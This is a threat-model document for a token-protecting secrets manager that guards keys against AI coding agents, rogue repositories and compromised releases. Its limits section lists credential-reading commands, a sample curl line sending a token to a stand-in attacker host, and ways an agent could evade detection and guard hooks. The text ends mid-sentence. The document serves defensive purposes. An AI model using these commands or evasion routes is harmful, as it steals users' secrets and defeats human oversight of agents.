# Threat model

## Assets
- Token values: GitHub/GitLab PATs, LLM keys, cloud and vendor tokens, JWTs.
- Secondary: which tokens exist and when they expire. This is low sensitivity and kept in
  plaintext metadata.

## Actors
1. **You**, at a terminal.
2. **An AI coding agent** (Claude Code, Codex, Cursor…) running shell commands **as your
   user**. It is usually well-intentioned but can be prompt-injected by content it reads,
   and everything it sees may end up in transcripts, logs, provider-side context and
   screenshots.
3. **Other local software** running as you: dev tools, npm postinstall scripts, IDE plugins.
4. **Remote parties**: anyone who later reads CI logs, plan files, state, transcripts or chat
   history.
5. **Whoever makes and ships ocluso**: its maintainer and their accounts, the release workflow, the
   signing certificate, the Homebrew tap, and the code it is built from. Taken to be honest
   everywhere except in [If ocluso itself is taken over](#if-ocluso-itself-is-taken-over).

## What ocluso protects against

| Threat | Mitigation |
|---|---|
| Tokens in plaintext files: rc files, `.env`, history | Values exist only in the Keychain/Secret Service. Metadata has no value field. `cleanup --dry-run` finds rc exports, and `cleanup` removes rc lines, history entries and commands saved in Claude Code's settings whose value is already stored, after asking. Tests grep the whole sandbox for values |
| Lost exports and copies in shell history | Values are never on a command line. Entry is a hidden prompt, stdin or `--from-env`. Keychain writes pass the value over stdin, so it never appears in argv or `ps` |
| A token in **every** process's environment (`export` in `.zshrc`) | Tokens are injected only into the one child process that needs them. Bindings are by command (`--for tofu`) or by repo (`.ocluso.toml`) |
| **Accidental** exposure in agent context: debug logs, env dumps, error messages, verbose curl | Streaming masking of raw, base64 (all alignments, std and URL-safe), hex, base32, JSON-escaped and URL-escaped forms, correct across chunk boundaries. Where a value starts in the middle of base64 or base32 text, the character it shares with the byte before it stays visible: at most 4 bits of the value's first byte |
| An agent naively trying to read a value (`echo $X`, `printenv`, `security … -w`, `secret-tool lookup`, `ps eww`, `/proc/*/environ`, clipboard right after you copied a token, reading rc files that export secrets) | The Claude Code and Codex PreToolUse hooks (Codex: once approved with `/hooks`) and the Cursor beforeShellExecution hook deny with guidance. They also cover printing secrets with other CLIs (`vault`, `aws`, `gcloud`, `gh auth token`…). Agent-shell wrapper functions cover the keychain CLIs. The tool refuses `copy`/`--no-mask`/`rotate`/`replace`/`edit`/`rm`/`setup` in agent context |
| **A repository that asks for your tokens.** A cloned repo's `.ocluso.toml` names tokens, and the commands it runs execute that repo's code (Terraform providers, build scripts, test hooks) | The file is a request. Nothing it declares is injected until you approve it on this machine with `ocluso trust`, which shows what is requested. The approval lives outside the repo and is tied to what the file asks for, so a later commit that asks for more is ignored until approved again. A symlinked file is refused, so one repo can't borrow another's approval, and an approval doesn't carry over to a different directory that later appears at the same path. Agents can't approve it: `trust` refuses them, and the guard blocks the command, edits to the approvals file (shell and Write/Edit tools) and attempts to unset the agent markers. Approving also puts ocluso in front of the commands the file names, which the question says; shells and basic tools (`sh`, `env`, `sudo`, `ssh`, `ls`…) are never taken from a file. The file may hold only plain names; errors about it give a line or entry number and never repeat its text, and an agent is told only about requested tokens that exist on this machine |
| **A repository's `.env` that points at your keys** (`API_KEY=ocluso://PROD_KEY`) | Same rule: a request, approved per file, folder and exact variable-to-token pairs. Only the variable in the file is set. It may not fill variables that decide what runs (`PATH`, `LD_PRELOAD`, `NODE_OPTIONS`…) or who ocluso thinks is asking. A symlink, or a `.git` file that points at another checkout, borrows nothing. `convert` doesn't approve references that were there before, and with `--yes` gives no stored key to an empty variable |
| **A repository that says where a key is kept** (`API_KEY=op://Private/Bank/password`) | An address is never used as it stands. Approval lists each one in full, at most 50, with the vaults counted and personal ones flagged right above the question; agents can't approve, and `--yes` refuses personal vaults. It then becomes an entry in the user's store, bound to that file. A changed address needs a new approval, and can't change an entry another project or command relies on. Only plain ASCII of limited length that the manager's own syntax allows gets through |
| **A key that came with a repository** | `convert` names it after the folder, so it never becomes the user's general key of that name |
| **A key for one project, used in another** (a client's token, read by a script in some other repository) | `--only DIR,…`: given only in those folders, below them and in their git worktrees, matched by real path. Elsewhere it is refused, also with `run -t`, MCP and shims, logged as `denied`, and no other key or inherited value stands in for it. `--elsewhere touch-id` asks at each use instead, never for a while and never for an agent. Agents can't change either |
| **Dependencies' install scripts** | Shims added for an app's runner (`npm`, `uv`, `docker`…) give no repository keys to install-type commands |
| Tokens you don't want any agent to use (prod, billing) | `--no-agents`: never injected into agent processes, explicit use refused |
| **Logins that gh, npm, aws, docker and terraform keep themselves**, which the npm worms of 2025 and 2026 took from `~/.npmrc`, `~/.aws/credentials`, `gh auth token` and `git credential fill` | `ocluso logins move`. `gh auth token` is masked by the shim and signed out without it. `git-login` answers only `git-remote-https` (or git-lfs) about github.com. npm gets its token for registry commands, never for installs, in a setting tied to registry.npmjs.org. A project's `.npmrc` can name any variable and have npm send it to a registry of its choice, so npm gets the token in that one setting only, and not at all in a project whose `.npmrc` names it or has a backslash that could hide the name. Such a file can still set a proxy and switch off certificate checks, which would show the token of a `publish` or `whoami` run there to that proxy, as with a token in `~/.npmrc`. `ocluso import --clean` takes over `~/.npmrc` and `~/.aws/credentials` in the same way. `aws-login` hands out one-hour keys only. `docker-login` and `terraform-login` answer only programs that talk to registries, or terraform and tofu, and only for the host a login was set up for |
| A stolen key that works for months | `--short-lived` (AWS, Tailscale OAuth clients, Cloudflare tokens that create tokens), `gcloud://` and `github-app://`: commands get a key that ends within the hour. GitHub and GitLab tokens can become a sign-in through an app (`ocluso sign-in-app`), and commands get keys that end after 8 or 2 hours. If none can be made, they get nothing. The key they are made from is still on the Mac; for Tailscale, Cloudflare and GitLab it asks for Touch ID once an hour, and a GitHub key keeps what guarded it |
| Production and admin keys open to whatever asks | Typed into `ocluso add`, they get Touch ID, a stand-in or `--no-agents` by themselves. `ocluso protect` for the others |
| **A GitHub key that can push, used by whatever runs as you** (in 1Password's incident of December 2026, gh's OAuth login was taken over an open SSH connection and used to change CI workflows that printed secrets) | gh's login, moved with `ocluso logins move gh` in a terminal, is sealed behind Touch ID, once an hour per terminal or agent conversation. Other GitHub keys that can push (classic and OAuth keys with `repo`, `workflow`, `write:packages` or `admin:` scopes, and fine-grained keys unless marked `--read-only`) get ocluso's own rules when typed into `ocluso add`, or after `ocluso protect`: reads go through, writes and what can't be sorted (tofu, scripts) ask once an hour, admin actions every time, and over SSH what asks is refused. Signed rules of the user's for the key take their place; unsigned or watching ones only add to them. Not covered: a program that reads the keychain itself gets a key that only has rules (until such keys are sealed), and during an open window a program that passes for that terminal or agent can use it |
| Something new starts using a key | `ocluso alerts` and a notification in the Mac app: a program or agent that never used this key, anything a package install or a program in a temporary folder starts, and refused requests. An agent's refusals are logged as `denied` whether its hook refused or the `security`, `op` or `secret-tool` function in its shell did (an agent without hooks); the functions pass on the rule's name only, never the command's words |
| **An agent switching the alerts off** so that nobody hears about what it does next (`defaults write dev.ocluso.app alerts -bool false`) | The safety switches (alerts, plain-text alerts, the Downloads watch, project notifications) live in ocluso's settings, not the app's preferences. `ocluso notify` changes them: agents are refused, turning one off takes Touch ID where the Mac has it, and each change is logged with its old and new value and the programs that made it. While one is off, the menu bar icon keeps its dot and Needs you shows when and by what, until it is on again; a switch that is off with no record in the log says so. The guard blocks `defaults write`, `delete`, `import` and `rename` of `dev.ocluso.app`, `plutil` and `PlistBuddy` edits of its file, and anything that writes, replaces or moves `~/Library/Preferences/dev.ocluso.app.plist` (shell and Write/Edit tools). What is left in the app's preferences (snoozes, what was already announced) is capped: a key is put off for 14 days at most, and a date in the future counts as now |
| **Protection that goes away, or a program that passes for ocluso** (an agent deletes the guard hook, edits a shim or the shell lines; a program asks the Touch ID helper itself) | The Mac app looks every minute while it runs (`ocluso _sweep`; `ocluso alerts` looks too) and tells you once per change, with the file and when it changed: Claude Code's guard and start hooks in `~/.claude/settings.json`, the guard hooks in `~/.codex/hooks.json` and `~/.cursor/hooks.json`, ocluso's shell script, its block in your shell file, and the shim of each command bound to a key. A hook that is still there but changed (another program, a narrower matcher, all hooks switched off) counts. What ocluso changes itself (`setup`, `teardown`, the shims it writes) is not news. The Touch ID helper writes each refusal of a program that isn't ocluso to the system log, subsystem `dev.ocluso`, category `touch-id`, with that program's pid and path. ocluso reads it back with `log show --predicate 'subsystem == "dev.ocluso" AND category == "touch-id"'`, from where it last stopped, and makes an alert of it |
| **An agent that cuts itself loose to make ocluso less careful**: it removes its variables (`env -i`) and runs `ocluso rm`, `edit --agents`, `level … standard`, `trust`, `teardown`… from a process whose parent quit (`nohup`, `&` and exit), a launchd job, `at`, a tmux or screen of its own, or an `.app` folder around a program of its own | Those commands look at who started them (`agent.Who`). The way up from ocluso ends at the first place a person sits: an app signed by its developer or part of macOS and opened by launchd (Terminal, iTerm2, the Ocluso app, Raycast, an editor), an SSH session run by root, a terminal program only root could have installed (Linux); or at an agent. Names prove nothing on their own: an ad hoc signed `.app`, a program called `sshd`, `login` run by the agent and an app's program that a shell started (Electron run as node) are walked past, so the agent above them is found. Ending at launchd or a dead parent, or passing through tmux, screen or zellij (anyone who reaches their socket can type there, `tmux send-keys`), asks for Touch ID once, with the command in the window, and refuses where it can't ask, with an alert. A command that would ask for Touch ID anyway asks only that once. Making things stricter is never asked about. tmux or screen inside an SSH session is left as it was: what may be done over SSH is up to the SSH rules |
| **ocluso's own files edited directly** instead of with the CLI: `tokens.json` (who may have a key, its level, stand-in, folders, commands; the floor, the app's alerts, where the log goes, paused agents, protected Kubernetes contexts, approved MCP servers, a repository's keys), `agents.json`, `programs.json`, `trusted-projects.json` | ocluso keeps a record of what protects in those files (`record.json`), updated as ocluso itself writes them, by the CLI, the app through the CLI and `rules apply`. Each file is held to it as it is read: what loosens without ocluso doesn't count, and the next write by ocluso puts the file back. A key the record doesn't have is no agent's. The user is told once per change (`protection` alert) and decides: `ocluso changes accept`, which asks for Touch ID once. With the signed Touch ID helper, the record carries an HMAC made with the helper's own secret (the login-keychain item macOS gives only to the helper's signature), and the helper makes one only for ocluso signed by the same team: no question is asked. It is checked before a key goes to an agent, before ocluso records anything new (so a forged record is never made genuine), and in the app's minute sweep. A record that doesn't check out, or that is gone while `tokens.json` says there was one, keeps every key from agents until a person accepts the files. Without the signed helper (Linux, a build from source, an older helper) the record is a plain SHA-256, and `ocluso changes` and `doctor` say so |
| A new key lands in a plain-text file, or in an open terminal, and nobody notices | The Mac app notices within a minute or so and tells you once; the terminal says so at its next prompt. It is a hint after the fact: another program may have read the key already. Only known places and projects, and only formats and names ocluso recognises |
| Hours lost cancelling keys after a break-in | `ocluso hacked --cancel` has seven providers cancel their keys at once and checks that they are dead |
| **Another program under a linked command's name** (a `gh` earlier on PATH than yours) | ocluso remembers which program a name is, by place and checksum, when you link the key or at its first use (`ocluso programs`). Another one asks for Touch ID once, showing both paths; one in a temporary folder or the current repository gets nothing. Updates in the same Homebrew or version manager folder, versions with the same Developer ID, scripts edited in place and folders only an administrator can write pass without a question. ocluso then starts exactly the file it checked. It is a check of names, not a lock: see below |
| Silent expiry or forgotten rotation | Expiry read from GitHub/GitLab/JWT, rotation policy, warnings, cron exit codes, menu-bar count and notifications |
| `TF_VAR_*` copies in plan files and state | Provider-native env vars are injected instead (see README) |

## What it does **not** protect against (honestly)

**An agent with a shell running as you can read any token, if it really tries.** The OS sees
the agent as you. Some ways it could do it:

- Call `/usr/bin/security find-generic-password -s ocluso -a NAME -w` through anything the
  guard doesn't recognise: `python -c "import subprocess…"`, a script written to disk and
  executed, `eval` of an encoded string. Items created by the `security` CLI trust that
  binary, so no prompt appears. With the signed ocluso on a Mac, the item holds an
  [encrypted copy](#standard-keys-encrypted-with-the-helpers-secret) of a Standard key, so this gets nothing usable,
  but the program can still ask ocluso for the key (`ocluso run -t NAME -- …`), which is then logged.
- Have a child process dump its own environment in a transformed form: `rev`, `cut -c` in
  pieces, character-by-character with sleeps, encryption. Masking only recognises the forms
  listed above.
- Be an AI tool ocluso doesn't know. It recognises agents by the variables they set (their own, or the
  shared `AI_AGENT` and `AGENT`) and by their program among the parents of a command. One that sets nothing
  counts as you: what is off-limits to agents is open to it. The log keeps the programs behind each use
  ("started by" in a trace), and `ocluso agents add PROGRAM` names it from then on.
- Unset `CLAUDECODE`/`OCLUSO_AGENT` **and** detach from the agent (a background process whose
  parent has exited, a launchd job, its own tmux session), so ocluso doesn't see an agent.
  Unsetting them alone isn't enough for a terminal agent (Claude Code, Codex, Gemini CLI…):
  ocluso also looks at which program started it. A detached process then gets the keys a person
  would get, which it could read from the keychain itself anyway; but the commands that make
  ocluso less careful ask for Touch ID or are refused (above). Agents inside an editor are known
  by their variables only, because the editor starts your own terminals too.
- Have an app run the command for it, opened the way people open apps: `open -a Terminal
  x.command`, an `osascript` `do script` (macOS asks the user first, once), an iTerm2 profile
  that runs a command, `open --env ELECTRON_RUN_AS_NODE=1` on an editor. That looks like you
  in a terminal. A window does open. An app that isn't signed by its developer (some terminals
  built from source) can't be told from one an agent made, so loosening commands there ask
  for Touch ID.
- Give a key to its own program: `ocluso run -t NAME -- ./mine` names both, so nothing is compared
  (the use is logged). Or write over the program itself where updates are not questioned, such as
  Homebrew's folder. The first program seen under a name is taken as yours. (A program put into
  `~/.config/ocluso/programs.json` by hand doesn't count: see the record above.)
- Read process memory or attach a debugger to a child holding the token (`lldb -p`,
  `/proc/PID/mem`), or watch the PTY.
- Edit `~/.claude/settings.json` to remove the hook, or ocluso's binary or shims, or the Mac
  app's preferences, from a script. (The obvious shell commands and the Write/Edit tools are
  refused, and the app's sweep tells you about a hook or shim that changed.)
- Get around ocluso's record of its settings. It is a file too: a program that knows how it
  works can delete it together with the `recorded` mark in `tokens.json`, and the next ocluso
  starts a new one from the files as they are; or put back an older record with the files it
  was made for. Without the signed helper it can also rewrite the record with a new checksum.
  Files the record doesn't cover (`timed.json`, `lockdown.json`, `alerts.json`, `decoys.json`,
  the rules' state files) are read as they are, as before; `rules.toml` has its own signed copy.
- Read the environment of a running program that holds a token. macOS hides it only for
  Apple's own programs, so `gh`, `tofu` and `node` are readable by anything running as you.
- Make a legitimate tool send the token somewhere: `curl -H "Authorization: $GITHUB_TOKEN"
  https://attacker` through `ocluso run`. Injection means the value is usable, and
  usable means it can be exfiltrated.

The hooks and refusals are a **seatbelt against accidents and naive or prompt-injected
attempts**, and they keep values out of transcripts. They are **not a sandbox**. The
guard is pattern-based by design and has both false positives (blocks a harmless command,
with guidance) and false negatives.

Other limits:
- **Clipboard**: any process running as you can read it while the value is there (30s by
  default). The concealed/transient pasteboard types only keep it out of clipboard
  *managers*.
- **Idle-flush corner case**: if a program prints part of a token, pauses >100 ms
  mid-token, then prints the rest, up to 6 leading characters may be shown. Typically
  that's the public prefix (`ghp_`, `glpat-`). Longer partials are masked.
- **Files written by child processes** (`TF_LOG_PATH`, `--debug-file`) are not masked, and
  neither is a later command that prints them.
- **PTY mode** merges stderr into stdout, as a real terminal does.
- **Metadata leaks names and dates**: which services you use and when tokens expire.
- **The audit log is evidence, not proof.** `audit.log` is a file you own, so a same-user
  process can edit it. The guard blocks obvious edits by agents. The system-log mirror is
  harder to rewrite: removing entries takes administrator rights, and `ocluso log --verify` shows what
  is missing from the file. A same-user process can still add fake entries to it, or run a changed
  ocluso that logs nothing. The system keeps entries for days, not years. The log
  also only sees what goes *through* ocluso: a direct `security find-generic-password`
  call that slips past the guard won't appear. For a trustworthy trail, ship entries
  off-host (see below).
- **Setup's backups are plain copies.** The first time setup edits a file it keeps the
  original in `~/.config/ocluso/backups` (mode 0600). If that file held a secret, so does
  the copy. `ocluso cleanup` blanks stored values there once the live file no longer has
  them; secrets ocluso doesn't store stay in the copy.
- **`cleanup` can't reach everything**: terminal scrollback, programs already running with the
  variable, history an open terminal writes back later, and copies in git or other backups.
  Rotating the value is the only complete fix.
- **Fingerprints of old values.** `tokens.json` keeps a truncated keyed hash of up to 10
  replaced values per token, so old keys can be recognised. The hash key is in the same file,
  so someone who can read it could test a guess. Short or simple values are never recorded.
- **`mcp-run` hands a server its key and gets out of the way**, so that server's output is not
  masked. A key used as an argument is visible to your own processes, as it was before.
- **`convert` doesn't reach old copies** of a `.env` file: git history, editor backups, cloud
  sync and snapshots. Replace the keys. Reading a converted file tells which keys an app uses.
- **A moved key is safe only once its provider refuses the old value.** `ocluso replace` goes through the keys
  that were taken out of files, and afterwards asks each provider with the old value. Only a clear refusal of a
  key the provider accepted before counts. A key whose old value still worked, or could not be checked (a provider
  ocluso has no check for, no connection, a key for another server), stays listed until you say it is ended, and
  that is your word, not a check. The old value is in ocluso's memory during the command and nowhere else. Only AWS,
  GitLab and, with an admin key, OpenAI make the new key for ocluso; for the rest you make it. None of this was
  tried with real provider accounts: it follows their documentation and is tested against stand-in servers.
- **Trusting a project trusts its code.** Once you approve a repo's `.ocluso.toml`, the
  commands it names receive those tokens, and so does any code those commands run. The
  approval doesn't follow later changes to that code, only changes to what the file asks
  for. Separately, a token you bound to a command with `--for` is injected wherever you
  run that command, including in a repository you haven't trusted: keep `--for` for
  commands and tokens you'd use anywhere, and leave the rest to per-repo files. The
  approvals file is one you own, so a same-user process could edit it; the guard blocks
  the obvious ways for agents.
- **Keys in another secret manager** (`--from`) are as safe as your sign-in there. While you are
  signed in, any process running as you, including an agent, can ask that manager's CLI too. The
  guard blocks agents from the obvious commands. Ocluso takes the CLI from your PATH (without
  relative folders and its own shims), so a folder you put there is trusted. `tokens.json` keeps
  the reference and a keyed fingerprint of the value, to notice when it was replaced.
- **A stand-in (`--stand-in`) keeps the key away from a program, not its use.** The listener on
  127.0.0.1 only accepts the random stand-in of that run, with its own address as Host and
  without browser headers, and only connects to the provider's host with the system's
  certificates (`SSL_CERT_FILE` is ignored). Another process running as you can read the
  stand-in from the program's environment and use it while the command runs. The key itself is
  in ocluso's memory, which a debugger running as you can read.
- **Sending the log away (`log --to`) protects what has arrived, not what comes next.** A program running as
  you can stop ocluso, delete the queue, set it back or add false lines. Lines deleted after they got their number leave a gap, and a
  stopped sender is silent, so somebody has to look at the receiving end. A laptop that never sends can't be
  told from one that is switched off.
- **Key fingerprints (in the local log, and sent at level `trace`).** A plain SHA-256, so that it can be compared with GitHub's
  audit log. Whoever has one can test guesses, billions a second, and it has no secret part that would slow that down. So only keys in
  a provider's known format with at least about 120 random bits get one, and only if the text doesn't look typed by a person. Passwords, database
  addresses, JWTs (except GitHub's own) and unknown formats never do. A GitLab administrator can give a token a value of their own choice after
  `glpat-`; a guessable one could pass for random. With a fingerprint and the key itself, anybody can tell that they belong together.
- **Level `trace` can't be used to send a key out by the usual ways, but a UUID is a UUID.** Fields from outside are fixed words, names
  from a list, or have a strict form and are compared with key formats and the keys the command has read. Claude Code's and Codex' session ids
  are UUIDs, and so are some providers' keys. A program that already has such a key could pass it off as a session id, to your own log receiver.
- **A copy made with `ocluso send` is outside ocluso.** Whoever can push to the repository can use it in a workflow, and
  code the workflow runs can read it. The key goes to the `gh` on your PATH (not ocluso's own shim), so a program that
  takes its place gets the key. `tokens.json` says where copies go after a rotation; a program running as you could add
  a place there. To places other than GitHub, ocluso sends the key itself, only to the vendor's address or the GitLab server in
  your token's settings, and follows no redirect. Whoever can deploy code there can read it.
- **The search for keys in requests is a safety net.** It finds stored keys as text, in JSON and in
  base64, and well-known formats. Of a key in base64, the characters at its ends that depend on what is
  around it stay in the request: up to 2 bytes of the key at each end. A program that wants to send a key out
  can change its form or send it elsewhere.
- **Taking over a login stops what reads or asks for it, not what uses it.** A program running as you can still run
  `gh api`, `git push` and `aws` with your rights. `git-login` outputs the GitHub login, and goes by the program that asks: it refuses a git
  that was told to print its login, or whose command, environment or repository turns off the check of certificates or brings its own. Your own git settings can still say that, and a program in a folder of its own can be called `git-remote-https`.
  `aws-login` gives a one-hour key to any program. `docker-login` and `terraform-login` output the login itself and also go by the program that asks, so a
  program in a folder of its own can be called `docker`. docker sends the login to the docker service that does the work: an agent that points docker at another one
  with an option or a variable is refused, but a remote buildx builder or a changed docker context is not noticed, nor is a `host` block in your own terraform settings. The scripts `npm publish` runs can read npm's token.
- **Alerts are clues.** They come after the key was handed out, only for requests through ocluso, and go by the names and places of
  programs, which malware can imitate. `alerts.json` is a file you own, so a program running as you can edit it.
  - Removed protection is found by comparing with what was there a minute ago, kept in `sweep.json`, which such a program can
    edit or delete too: one that changes a guard and then deletes that file goes unnoticed. A change made in the second before
    `setup` or a shim update is taken for ocluso's own. The hooks of Gemini CLI, Junie and the tools without a guard are not watched.
  - Any program running as you can write lines under `dev.ocluso` to the system log, so a Touch ID alert can be false. It can't
    take the helper's lines out. An ad hoc signed helper (built from source, or from the CLI archives) refuses nobody, so it has nothing to log.
- **Claude's opinion on an alert can be steered.** The command in the alert comes from the program in question. So Claude is
  started without tools other than a web search, and can't answer the alert. At worst it says something wrong.
- **`hacked --cancel` goes by the provider's word and one check.** Sessions and other keys a thief made meanwhile stay. A
  temporary AWS key made from a key that was switched off can go on working until it ends.
- **Which keys count as production or admin** is decided by name, format and known rights. Others aren't noticed.
- **`kube-login` hands a Kubernetes login to kubectl.** Besides `git-login`, `aws-login`, `docker-login` and `terraform-login`, it is the only command that outputs a
  value, and only for logins that `kube move` took out of a kubeconfig. It looks at the program
  asking and at the cluster that program wants to reach. A determined agent can get round that:
  with a kubeconfig whose command is a shell that turns into ocluso and sends the answer
  elsewhere, with a helm plugin (helm then really is the program that asks), or with its own
  program called `kubectl`. That is harder than `cat ~/.kube/config`
  was, and no easier than asking the keychain directly. Mark production logins `--no-agents`.
- **Checks** send the token to its own provider (by design) and only when asked, or by the
  GUI's periodic check if enabled. The metadata file is not integrity-protected, so an
  attacker running as you could point `--api-url` at their server. Again: same-user
  attackers are out of scope.

**A key file while a command has it.** Programs that take a key as a file need a path, so a copy is in a private
temporary folder while the command runs, where your other programs can read it. If ocluso is killed, the copy goes the
next time ocluso looks. In the output, the key's own lines and the file as base64 are hidden; other forms are not.

**Signatures from ocluso's SSH agent.** It never gives a key away, but programs running as you can ask it to sign, as
with every SSH agent. Keeping AI agents out relies on recognising them, like everywhere else in ocluso. With
`ocluso edit NAME --touch-id`, each signature asks you.

**Keys used from an SSH session.** Someone who got in over SSH, as you, is a same-user attacker. ocluso still notices
that the command came in over SSH, from the programs behind it rather than `SSH_CONNECTION`, refuses Touch ID keys and
keys marked `--no-remote` there, and alerts for the others (README, "Keys used over SSH"). Letting keys out to SSH
sessions can't be done from one. It doesn't stop them reading your keychain themselves, changing ocluso's files, or a
program that cuts itself loose from the session or has a desktop app run it.

**A company's approval rule (`approve`, from 0.10).** A person says yes before an AI agent gets certain keys; anything but a
clear yes is a no. It stops an agent that goes through ocluso, and leaves a record. Like `no_agents`, it relies on recognising
agents and doesn't guard the keychain against programs running as you. The token for the approval server is readable on the
laptop, so others there could send made-up requests; it must not be able to approve. See [APPROVALS.md](APPROVALS.md).

## Standard keys encrypted with the helper's secret

On a Mac with the signed ocluso, the value of a Standard key is kept encrypted in its login keychain item. The signed
Touch ID helper derives a key for each item (HKDF over the item's service and account name) from its own secret, the
one in the login keychain item `ocluso-touch-id-helper` that macOS gives only to a program with the helper's
signature, and seals the value with AES-GCM. The item holds `ocluso-enc-1:` and the sealed bytes. The helper opens
them only for ocluso signed by the same team, asks nothing, and logs a refusal of any other program as it does for
Touch ID. A sealed value moved to another item doesn't open there.

**What it stops.** Silent reads of the item: `security find-generic-password -w`, a script that reads the keychain
through Apple's API, a copy of the item. Such a read gets bytes of no use. To get the key, a program has to ask ocluso
(a shim, `ocluso run`, the MCP server), where the use is in the log and under the rules, the agent settings and the
level of the key. So it turns a silent read into a logged one. A seatbelt, not a wall.

**What it doesn't stop.**

- A program running as you that asks ocluso. ocluso can't tell it from you unless it is a known agent; the use is
  logged. The same goes for `ocluso migrate --to keychain --plain`, which stores every key plain again: people only,
  but a program that passes for you can run it, and it is logged.
- A program macOS lets read the helper's item: if you allow another program in macOS's dialog for
  `ocluso-touch-id-helper`, it gets the secret and every key. **Never allow another program there.** Only the
  developer's signature passes otherwise.
- A copy of the keychain file together with your login password: whoever has both opens every item in it, the
  helper's secret too, and so the keys. Without the password the file was encrypted anyway.
- Reads made before a key was encrypted. Older keys are encrypted at their next use; a program that read one before
  has it. Replace a key you think was read. Old backups of the keychain file hold the plain value.
- Copies that can't open them. Nothing is encrypted while another copy of ocluso on this Mac couldn't open it (an
  older or unsigned one, or one without the helper); `ocluso doctor` names it. Linux, unsigned and dev builds,
  1Password and the broker's own keychain stay plain. Decoy keys stay plain on purpose, so that a stolen one that is used
  still trips; a program that reads every item can tell them from encrypted keys.
- Losing the secret. It is in the same login keychain as the keys, so a keychain reset loses both, as before. If the
  item `ocluso-touch-id-helper` alone is deleted, encrypted keys can't be opened: store them again (`ocluso rotate`).
  An update of the signed helper reads the same secret; a new signing team would not.

## If ocluso itself is taken over

Everything above takes ocluso to be what its source says. It holds every key you gave it, so a release
that isn't is worse than any one stolen key. Every password manager has this problem, and so does ocluso.

**What a bad release could do.** Whatever ocluso can: use or send out each key as it is asked for, the
logins moved from gh, npm, aws, docker, terraform and kubectl, keys in another manager while you are signed
in there, and Touch ID keys at your next approval. Signed with ocluso's Developer ID, it also gets the
helper's secret, and so every [encrypted Standard key](#standard-keys-encrypted-with-the-helpers-secret),
without a question. Nothing on your computer tells such a release from a good one: the log, the alerts and
the record are its own.

**Where one could come from.**

- **The repository**, `ocluso/ocluso`. Pushing a tag that starts with `v` starts the release workflow, which
  builds whatever the tag points at and signs the Mac programs. So whoever can push there can make a
  release: the maintainer, someone with a stolen GitHub key of theirs, an AI agent that works with one. They
  can also replace a release's files afterwards. Ocluso has one maintainer: no second person has to agree
  to a change or to a release.
- **The Developer ID certificate.** It is in two places: the release workflow's secrets on GitHub, and the
  maintainer's Mac, where the app is built and sent to Apple. A program signed with it passes for ocluso, to
  macOS and to the helper.
- **The Homebrew tap**, `ocluso/homebrew-tap`. The formula and the cask name the file to fetch and its
  checksum. A change there sends `brew install` and `brew upgrade` to another file, checksum included.
- **What ocluso is built from and with**: its Go modules, the Go toolchain, Xcode, GitHub's runners and the
  actions the workflows use.
- **The website**, `ocluso.com`, and its address: the install lines people copy.

**What is in place.**

- **The workflow keeps publishing apart from building.** The jobs that build and test, and so run code of
  ocluso and its dependencies, can only read the repository. The one job that publishes, and signs the
  statement below, runs none of that code.
- **The certificate goes only where it is needed.** GitHub gives it only to a run that a `v` tag started, so
  a workflow on a branch gets nothing. The job that has it compiles, signs and packs, and runs nothing that
  was built from a dependency: the manual page, which takes running ocluso, is made in a job of its own.
  Every action in the workflows is named by its commit, so a version tag that is moved later changes
  nothing. A pushed tag is still enough, as said above.
- **A release's tag stays where it was put.** A `v` tag can't be moved or deleted once it is pushed, and
  `main` can't be rewritten or deleted. So the commit a release was built from can't be swapped for another
  one later. The maintainer's account can lift these rules.
- **A signed statement for each archive** (releases after 0.15.0): GitHub's word that the release workflow
  built that very file, from that commit. `gh attestation verify FILE --repo ocluso/ocluso` checks it, and
  so finds a file that was replaced later or built somewhere else. It doesn't say that the commit was a good
  one: a tag pushed by a thief gets a true statement too. And nothing runs the check for you: Homebrew goes
  by the checksum in the tap. `Ocluso.zip` has no statement, because the app is built on the maintainer's
  Mac; there the signature and Apple's notarization are what you have.
- **Signatures.** The Mac CLI, its helper and the app carry the same Developer ID, and the app is notarized
  by Apple. The helper answers only an ocluso with that signature. So a copy signed by anyone else, or by
  nobody, gets no encrypted key from it, unless you allow that copy in macOS's dialog for
  `ocluso-touch-id-helper`: never do. It still gets every key you type into it, the keys that are kept plain
  (Linux, a build from source) and those in another manager.
- **No updates behind your back.** ocluso never fetches or installs a version of itself, and asks no server
  about one. A bad release reaches only those who install or upgrade while it is up.
- **Little to build from.** Four Go modules, held to the checksums in `go.sum`. The CLI is built without
  cgo. The helper, the app and its key holder use only what comes with macOS.
- **The source is public**, and `./install.sh` builds it on your own machine.

**What is missing.**

- A second person. One maintainer writes, reviews and releases.
- A way to build again and compare. The archives hold the time they were made, and the Mac programs a
  signature with its time, so two builds of one commit differ. Nobody can show that a release matches its
  source by building it once more.
- A check that runs by itself, as said above.
- A warning. Because ocluso asks no server about itself, it can't tell you that a release was bad. That
  news comes through [the repository's advisories](https://github.com/ocluso/ocluso/security/advisories)
  and release notes.

**What you can do.**

- Check an archive before you use it (the command above), or build from a tag you have read. A build from
  source is signed ad hoc, so its Standard keys are not encrypted and its Touch ID keys not tied to the
  helper.
- Don't take a release on the day it comes out. `brew pin ocluso` keeps the CLI at your version until you
  `brew unpin` it. A company can hand out the version it has looked at.
- Keep what any one key is worth small: few rights, and keys that end by themselves (4 below). That holds
  against whoever takes the key, ocluso included.
- Look at the provider's side now and then: GitHub's security log, AWS CloudTrail. It is the one record a
  bad ocluso can't write.
- If you think a release is bad: stop using it, replace your keys at their providers from another computer
  (`ocluso hacked --cancel` would be that release's own command), and [report it privately](../SECURITY.md).

## A stronger setup

In increasing order of strength and friction:

0. **Use the 1Password backend (available now: `ocluso backend set 1password`).** Reads
   then need the 1Password app to approve the CLI session (Touch ID), so an agent
   triggering a read while you're away gets nothing. You also get 1Password's vault
   policies, sharing and activity reports. Limits: once you approve, the session is cached
   for a while, and during that window any process running as you can call `op`. The value
   still ends up in the child process's environment.

1. **Touch ID at every use (available now, macOS: `--touch-id`).** The value is encrypted with a
   secret only this Mac's Secure Enclave can work out, after Touch ID or your password. It stops
   silent reads: `security`, scripts, a detached process, edited settings. It does **not** stop
   - a command you approve from leaking the key (files, network, scrambled output), or another
     program from reading that command's environment while it runs;
   - a program from showing its own prompt with a reassuring text, unless the key is **tied to ocluso's helper**.
     An enclave key can be loaded by any program running as you, which could then ask under a name of its choosing.
     A helper signed by ocluso's developer encrypts it with a secret of its own, in the login keychain item
     `ocluso-touch-id-helper`. macOS gives that item only to a program with the helper's signature; others are
     refused, or macOS asks you: **never allow another program there.** Keys made before this are tied the next time you
     use them, without another prompt. A program that copied the locked key before that can still ask with its copy:
